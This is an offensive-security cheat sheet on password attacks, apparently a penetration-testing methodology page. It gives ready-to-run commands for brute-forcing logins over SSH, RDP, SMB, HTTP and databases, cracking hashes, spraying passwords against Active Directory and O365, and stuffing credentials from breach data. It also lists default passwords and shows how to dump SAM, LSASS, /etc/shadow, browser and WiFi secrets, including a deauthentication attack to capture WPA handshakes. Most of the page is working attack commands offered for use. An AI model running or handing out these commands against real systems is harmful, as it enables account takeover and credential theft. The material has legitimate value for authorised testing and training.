# Password Attacks

## Summary

Password attacks encompass online brute-forcing, offline hash cracking, password spraying, credential stuffing, and credential extraction. These are among the most reliable attack vectors — weak and reused passwords remain the #1 initial access vector across engagements.

## Tools

| Tool | Description |
|------|-------------|
| Hashcat | GPU-accelerated offline hash cracker |
| John the Ripper | CPU/GPU offline hash cracker with format detection |
| Hydra | Online brute-force tool for 50+ protocols |
| Medusa | Parallel online brute-force tool |
| Ncrack | High-speed network auth cracker |
| CeWL | Custom wordlist generator from web content |
| Crunch | Charset-based wordlist generator |
| Spray | Password spraying tool for AD/O365 |
| SprayingToolkit | Lync/S4B/OWA password spraying |
| Mimikatz | Windows credential dumper |
| LaZagne | Multi-platform credential recovery |
| Secretsdump | Impacket tool for remote hash extraction |
| Responder | LLMNR/NBT-NS/MDNS poisoner for hash capture |
| hashid / hash-identifier | Hash type identification |

---

## Online Brute Force

### HTTP Forms

```bash
# Hydra — POST form
hydra -l admin -P /usr/share/wordlists/rockyou.txt TARGET_IP http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid credentials"

# Hydra — GET form
hydra -l admin -P wordlist.txt TARGET_IP http-get-form \
  "/login.php:user=^USER^&pass=^PASS^:F=incorrect"

# Hydra — Basic Auth
hydra -l admin -P wordlist.txt TARGET_IP http-get /admin/

# Hydra — with cookies and custom headers
hydra -l admin -P wordlist.txt TARGET_IP http-post-form \
  "/api/login:username=^USER^&password=^PASS^:H=Cookie\: session=abc123:F=401"

# Medusa
medusa -h TARGET_IP -u admin -P wordlist.txt -M http -m DIR:/admin -T 10

# ffuf for web brute-force
ffuf -u http://TARGET_IP/login -X POST \
  -d "username=admin&password=FUZZ" \
  -w wordlist.txt -H "Content-Type: application/x-www-form-urlencoded" \
  -fc 401 -t 50
```

### SSH

```bash
hydra -l root -P wordlist.txt ssh://TARGET_IP -t 4
hydra -L users.txt -P wordlist.txt ssh://TARGET_IP -t 4

# Medusa (often faster for SSH)
medusa -h TARGET_IP -u root -P wordlist.txt -M ssh -t 4

# Ncrack
ncrack -p 22 -u root -P wordlist.txt TARGET_IP

# Patator (flexible)
patator ssh_login host=TARGET_IP user=root password=FILE0 0=wordlist.txt
```

### FTP

```bash
hydra -l anonymous -P wordlist.txt ftp://TARGET_IP
hydra -L users.txt -P wordlist.txt ftp://TARGET_IP -t 10

# Check anonymous access first
ftp TARGET_IP
# > anonymous / anonymous@
```

### RDP

```bash
hydra -l administrator -P wordlist.txt rdp://TARGET_IP -t 4
ncrack -p 3389 -u administrator -P wordlist.txt TARGET_IP

# crowbar (better for RDP)
crowbar -b rdp -s TARGET_IP/32 -u administrator -C wordlist.txt -n 4
```

### SMB

```bash
hydra -l administrator -P wordlist.txt smb://TARGET_IP
netexec smb TARGET_IP -u administrator -p wordlist.txt
netexec smb TARGET_IP -u users.txt -p wordlist.txt --no-bruteforce  # Paired user:pass
netexec smb TARGET_IP -u users.txt -p passwords.txt  # All combinations
```

### Database Services

```bash
# MySQL
hydra -l root -P wordlist.txt mysql://TARGET_IP
medusa -h TARGET_IP -u root -P wordlist.txt -M mysql

# MSSQL
hydra -l sa -P wordlist.txt mssql://TARGET_IP
medusa -h TARGET_IP -u sa -P wordlist.txt -M mssql

# PostgreSQL
hydra -l postgres -P wordlist.txt postgres://TARGET_IP
medusa -h TARGET_IP -u postgres -P wordlist.txt -M postgres

# MongoDB (no auth check)
mongosh --host TARGET_IP --eval "db.adminCommand({listDatabases:1})"
```

### WinRM

```bash
netexec winrm TARGET_IP -u users.txt -p passwords.txt
evil-winrm -i TARGET_IP -u user -p password

# Spray across multiple targets
netexec winrm targets.txt -u user -p 'Password123!'
```

---

## Offline Hash Cracking

### Hash Identification

```bash
# hashid
hashid 'HASH_VALUE'
hashid -m 'HASH_VALUE'  # Show Hashcat mode

# hash-identifier
hash-identifier

# Common hash formats
# MD5:          32 hex chars (e.g., 5d41402abc4b2a76b9719d911017c592)
# SHA-1:        40 hex chars
# SHA-256:      64 hex chars
# SHA-512:      128 hex chars
# NTLM:         32 hex chars (same length as MD5)
# NTLMv2:       username::domain:challenge:hmac:blob
# bcrypt:       $2a$, $2b$, or $2y$ prefix
# Kerberoast:   $krb5tgs$23$* prefix
# AS-REP:       $krb5asrep$23$* prefix
```

### Hashcat

```bash
# Basic usage
hashcat -m MODE -a 0 hashes.txt wordlist.txt

# Common Hashcat modes
# 0     = MD5
# 100   = SHA-1
# 1400  = SHA-256
# 1800  = SHA-512 (Unix)
# 1000  = NTLM
# 3000  = LM
# 5500  = NTLMv1 / NTLMv1+ESS
# 5600  = NTLMv2
# 13100 = Kerberos 5 TGS-REP (Kerberoast)
# 18200 = Kerberos 5 AS-REP (AS-REP Roast)
# 3200  = bcrypt
# 500   = MD5crypt (Unix $1$)
# 7400  = SHA-256crypt (Unix $5$)
# 1800  = SHA-512crypt (Unix $6$)
# 2500  = WPA/WPA2
# 22000 = WPA-PBKDF2-PMKID+EAPOL
# 11600 = 7-Zip
# 13400 = KeePass
# 16800 = WPA-PMKID
# 11300 = Bitcoin wallet

# Dictionary attack
hashcat -m 1000 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt

# Dictionary + rules
hashcat -m 1000 ntlm_hashes.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 ntlm_hashes.txt wordlist.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule

# Brute-force (mask attack)
hashcat -m 1000 ntlm_hashes.txt -a 3 ?u?l?l?l?l?l?d?d  # Ullllldd
hashcat -m 1000 ntlm_hashes.txt -a 3 ?a?a?a?a?a?a       # 6-char all chars

# Mask charsets
# ?l = lowercase     ?u = uppercase     ?d = digits
# ?s = special chars  ?a = all           ?b = binary (0x00-0xff)

# Combinator attack
hashcat -m 1000 hashes.txt -a 1 wordlist1.txt wordlist2.txt

# Hybrid (wordlist + mask)
hashcat -m 1000 hashes.txt -a 6 wordlist.txt ?d?d?d?d  # word + 4 digits
hashcat -m 1000 hashes.txt -a 7 ?d?d?d?d wordlist.txt  # 4 digits + word

# Show cracked
hashcat -m 1000 hashes.txt --show

# Kerberoast
hashcat -m 13100 kerberoast_hashes.txt wordlist.txt -r best64.rule

# AS-REP Roast
hashcat -m 18200 asrep_hashes.txt wordlist.txt -r best64.rule
```

### John the Ripper

```bash
# Auto-detect hash type
john hashes.txt

# Specify format
john --format=NT hashes.txt --wordlist=wordlist.txt
john --format=Raw-MD5 hashes.txt --wordlist=wordlist.txt

# Common formats
# NT, LM, NTLMv2, krb5tgs, krb5asrep, bcrypt, sha512crypt, md5crypt, Raw-SHA256

# With rules
john --format=NT hashes.txt --wordlist=wordlist.txt --rules=best64

# Show cracked
john --show hashes.txt

# Extract hashes from files
keepass2john database.kdbx > keepass_hash.txt
zip2john protected.zip > zip_hash.txt
rar2john protected.rar > rar_hash.txt
ssh2john id_rsa > ssh_hash.txt
office2john document.docx > office_hash.txt
pdf2john document.pdf > pdf_hash.txt
```

---

## Wordlist Generation

### CeWL (Custom Word List Generator)

```bash
# Scrape website for words
cewl http://TARGET_SITE -w wordlist.txt
cewl http://TARGET_SITE -w wordlist.txt -d 3 -m 6  # Depth 3, min length 6
cewl http://TARGET_SITE -w wordlist.txt --with-numbers
cewl http://TARGET_SITE -e -w wordlist.txt  # Include emails
```

### Crunch

```bash
# Generate all 8-char combinations (lowercase + digits)
crunch 8 8 abcdefghijklmnopqrstuvwxyz0123456789 -o wordlist.txt

# Pattern-based
crunch 10 10 -t Company%%% -o wordlist.txt  # Company000 to Company999
# @ = lowercase  , = uppercase  % = numbers  ^ = special

# Charset-based
crunch 4 6 0123456789 -o pin_codes.txt
```

### Custom Rules and Mutations

```bash
# Hashcat rules for common password patterns
# Company + year: Company2024, Company2025!
# Season + year: Summer2024!, Winter2025
# Month + year: January2024!

# Generate from pattern
python3 -c "
months = ['January','February','March','April','May','June','July','August','September','October','November','December']
years = ['2023','2024','2025','2026']
suffixes = ['','!','!!','@','#','1','123']
for m in months:
    for y in years:
        for s in suffixes:
            print(f'{m}{y}{s}')
" > custom_wordlist.txt

# Username-based mutations
# username: jsmith → Jsmith1!, jsmith2024, JSmith123, j.smith!
```

---

## Password Spraying

### Domain Password Spraying

```bash
# NetExec — spray one password across many users
netexec smb DC_IP -u users.txt -p 'Spring2025!' -d DOMAIN
netexec smb DC_IP -u users.txt -p 'Company123!' -d DOMAIN --continue-on-success

# kerbrute — Kerberos-based (stealthier, no lockout on pre-auth)
kerbrute passwordspray -d DOMAIN --dc DC_IP users.txt 'Spring2025!'

# Spray multiple passwords (respect lockout policy)
# Check lockout policy first
netexec smb DC_IP -u user -p password --pass-pol
# Common: 5 attempts / 30 min lockout
# Spray 1 password, wait lockout window, spray next

# Rubeus (from Windows)
Rubeus.exe brute /passwords:passwords.txt /outfile:hits.txt /domain:DOMAIN
```

### O365 / Cloud Password Spraying

```bash
# MSOLSpray
python3 MSOLSpray.py --userlist users.txt --password 'Spring2025!' --url https://login.microsoftonline.com

# SprayingToolkit
python3 atomizer.py owa TARGET_DOMAIN users.txt 'Spring2025!'
python3 atomizer.py lync TARGET_DOMAIN users.txt 'Spring2025!'

# TREVORspray
trevorspray -u users.txt -p 'Spring2025!' --url https://login.microsoftonline.com/TENANT_ID

# Common spray passwords
# Season + Year + ! (Spring2025!, Summer2024!, Winter2024!)
# Company + digits (Company123!, Company2025)
# Welcome + digits (Welcome1!, Welcome123)
# Password + digits (Password1!, P@ssw0rd!)
# Month + Year (January2025!, March2025!)
```

---

## Credential Stuffing

```bash
# Use breach databases with matched user:pass pairs
# Tools: Sentry MBA, OpenBullet, custom scripts

# Check credential validity
netexec smb TARGET -u user_pass_pairs.txt -no-bruteforce

# Format: user:password or user@domain:password
# Sources: breach compilations, paste sites, dark web
```

---

## Default Credentials

```
# Common defaults to always try
admin:admin
admin:password
administrator:administrator
root:root
root:toor
test:test
guest:guest

# Network equipment
admin:admin (most consumer routers)
cisco:cisco
enable:enable (Cisco enable password)
admin:1234 (ZyXEL, Zyxel)
admin:motorola (Motorola)
ubnt:ubnt (Ubiquiti)

# Databases
root:<empty> (MySQL default)
postgres:postgres (PostgreSQL default)
sa:<empty> (MSSQL default)
mongoadmin:mongoadmin

# Web applications
admin:admin (Tomcat, Jenkins, many CMS)
tomcat:tomcat / tomcat:s3cret
admin:changeme
admin:password123

# Remote management
root:calvin (Dell iDRAC)
ADMIN:ADMIN (Supermicro IPMI)
admin:admin (HP iLO older versions)
admin:admin (Proxmox default if set)

# References
# https://github.com/ihebski/DefaultCreds-cheat-sheet
# https://www.cirt.net/passwords
# https://default-password.info/
```

---

## Password Policy Enumeration

```bash
# Windows domain — from authenticated session
netexec smb DC_IP -u user -p password --pass-pol
# Minimum length, complexity, lockout threshold, lockout duration, lockout observation window

# rpcclient
rpcclient -U 'user%password' DC_IP
> getdompwinfo
> enumdomusers

# ldapsearch
ldapsearch -x -H ldap://DC_IP -D "user@DOMAIN" -w password -b "DC=domain,DC=com" "(objectClass=domain)" ms-DS-MachineAccountQuota lockoutThreshold lockoutDuration minPwdLength

# enum4linux-ng
enum4linux-ng -A -u user -p password TARGET_IP

# Linux
cat /etc/login.defs  # PASS_MAX_DAYS, PASS_MIN_DAYS, PASS_MIN_LEN
cat /etc/pam.d/common-password  # pam_cracklib/pam_pwquality settings
chage -l username  # User-specific policy
```

---

## Hash Extraction

### Windows — SAM/SYSTEM/SECURITY

```bash
# Impacket secretsdump (remote, requires admin)
impacket-secretsdump DOMAIN/admin:password@TARGET_IP
impacket-secretsdump DOMAIN/admin@TARGET_IP -hashes :NTLM_HASH
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL

# From live system (requires SYSTEM/admin)
reg save HKLM\SAM C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
reg save HKLM\SECURITY C:\Temp\SECURITY

# Volume Shadow Copy
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Temp\SYSTEM
```

### Windows — LSASS

```bash
# Mimikatz
privilege::debug
sekurlsa::logonpasswords  # Cleartext, NTLM, Kerberos tickets
sekurlsa::wdigest          # WDigest passwords
lsadump::sam               # Local SAM hashes
lsadump::dcsync /user:DOMAIN\krbtgt  # DCSync

# Dump LSASS process memory
# Task Manager > lsass.exe > Create dump file
# Or: procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Or: comsvcs.dll (LOLBin)
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump PID C:\Temp\lsass.dmp full

# Parse dump offline with Mimikatz
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords

# pypykatz (Python alternative)
pypykatz lsa minidump lsass.dmp
```

### Linux — /etc/shadow

```bash
# Read shadow file (requires root)
cat /etc/shadow

# Format: username:$id$salt$hash:...
# $1$  = MD5
# $5$  = SHA-256
# $6$  = SHA-512
# $2a$ = bcrypt
# $y$  = yescrypt

# unshadow for John
unshadow /etc/passwd /etc/shadow > unshadowed.txt
john unshadowed.txt --wordlist=rockyou.txt

# Hashcat
hashcat -m 1800 shadow_hashes.txt rockyou.txt  # SHA-512crypt
```

### Browser Passwords

```bash
# LaZagne (multi-platform)
lazagne.exe all         # Windows
python3 laZagne.py all  # Linux

# SharpChrome / SharpDPAPI (Windows)
SharpChrome.exe logins
SharpDPAPI.exe triage

# Firefox
# Profiles at: ~/.mozilla/firefox/*.default/logins.json + key4.db
# Tool: firefox_decrypt
python3 firefox_decrypt.py

# Chrome
# Windows: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data
# Linux: ~/.config/google-chrome/Default/Login Data
# macOS: ~/Library/Application Support/Google/Chrome/Default/Login Data
```

### KeePass

```bash
# Extract hash
keepass2john database.kdbx > keepass_hash.txt

# Crack with Hashcat (mode 13400)
hashcat -m 13400 keepass_hash.txt wordlist.txt

# Crack with John
john keepass_hash.txt --wordlist=wordlist.txt

# CVE-2023-32784 — KeePass master password memory dump
# Dump process memory and search for password remnants
dotnet run --project KeePwn -- dump --pid KEEPASS_PID
```

### WiFi Passwords

```bash
# Windows — saved WiFi passwords
netsh wlan show profiles
netsh wlan show profile name="NETWORK" key=clear

# Linux — NetworkManager
cat /etc/NetworkManager/system-connections/*.nmconnection | grep psk=

# Capture WPA handshake
airmon-ng start wlan0
airodump-ng wlan0mon
airodump-ng -c CHANNEL --bssid BSSID -w capture wlan0mon
aireplay-ng -0 5 -a BSSID wlan0mon  # Deauth to force handshake

# Crack WPA
hashcat -m 22000 capture.hc22000 wordlist.txt
aircrack-ng -w wordlist.txt capture-01.cap

# PMKID attack (no client needed)
hcxdumptool -i wlan0mon -o capture.pcapng --active_beacon --enable_status=15
hcxpcapngtool -o capture.hc22000 capture.pcapng
hashcat -m 22000 capture.hc22000 wordlist.txt
```

---

## References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Methodology%20and%20Resources/Password%20Attacks
- https://hashcat.net/wiki/doku.php?id=example_hashes
- https://github.com/vanhauser-thc/thc-hydra
- https://github.com/openwall/john
- https://github.com/AlessandroZ/LaZagne
- https://github.com/gentilkiwi/mimikatz
- https://github.com/ihebski/DefaultCreds-cheat-sheet
- https://github.com/ropnop/kerbrute
